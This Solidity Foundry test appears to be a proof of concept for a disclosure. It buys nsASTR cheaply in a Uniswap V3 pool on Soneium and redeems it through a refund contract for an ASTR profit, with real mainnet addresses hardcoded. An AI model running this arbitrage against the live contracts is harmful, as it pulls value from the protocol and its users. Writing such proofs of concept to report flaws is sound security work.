// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IERC20A {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IUniV3PoolA {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external returns (int256 amount0, int256 amount1);
}
interface IRefundA {
    function requestRefund(uint256 amount) external;
    function refundStatus() external view returns (bool, uint256, uint256, uint256);
}

/// @notice PoC for residual refund-rate vs Uniswap-V3 ASTR/nsASTR spread on Soneium (dust economic arbitrage).
contract NeemoArbProofTest is Test {
    address constant ASTR = 0x2CAE934a1e84F693fbb78CA5ED3B0A6893259441;
    address constant NS = 0xc67476893C166c537afd9bc6bc87b3f228b44337;
    address constant REFUND = 0x87Fc20E38f158F088D0b66D7C626dA3f1AC238c6;
    address constant POOL = 0xA220915d382D249FCD60E340cCD26958B17345cA; // Uniswap V3 0.05% ASTR/nsASTR
    address constant WHALE = 0xA0b7108f28b4449354152334E14140b7A6d2070B; // ASTR holder (Sake pool contract)
    uint160 constant MIN_SQRT = 4295128740;

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == POOL, "only pool");
        if (amount0Delta > 0) IERC20A(ASTR).transfer(msg.sender, uint256(amount0Delta));
        if (amount1Delta > 0) IERC20A(NS).transfer(msg.sender, uint256(amount1Delta));
    }

    function setUp() public {
        vm.prank(WHALE);
        IERC20A(ASTR).transfer(address(this), 2000e18);
        IERC20A(NS).approve(REFUND, type(uint256).max);
    }

    function test_RefundRateSpreadArb() public {
        uint256 beforeAstr = IERC20A(ASTR).balanceOf(address(this));
        (int256 d0, int256 d1) = IUniV3PoolA(POOL).swap(address(this), true, 2000e18, MIN_SQRT, "");
        require(d0 > 0 && d1 < 0, "swap failed");
        uint256 nsOut = IERC20A(NS).balanceOf(address(this));
        IRefundA(REFUND).requestRefund(nsOut);
        uint256 afterAstr = IERC20A(ASTR).balanceOf(address(this));
        emit log_named_uint("ASTR spent", 2000e18);
        emit log_named_uint("nsASTR bought", nsOut);
        emit log_named_uint("ASTR after refund", afterAstr);
        emit log_named_uint("gross profit ASTR", afterAstr - beforeAstr);
        require(afterAstr > beforeAstr, "arb not profitable");
        require(afterAstr - beforeAstr > 10e18, "profit below quoter expectation");
    }
}
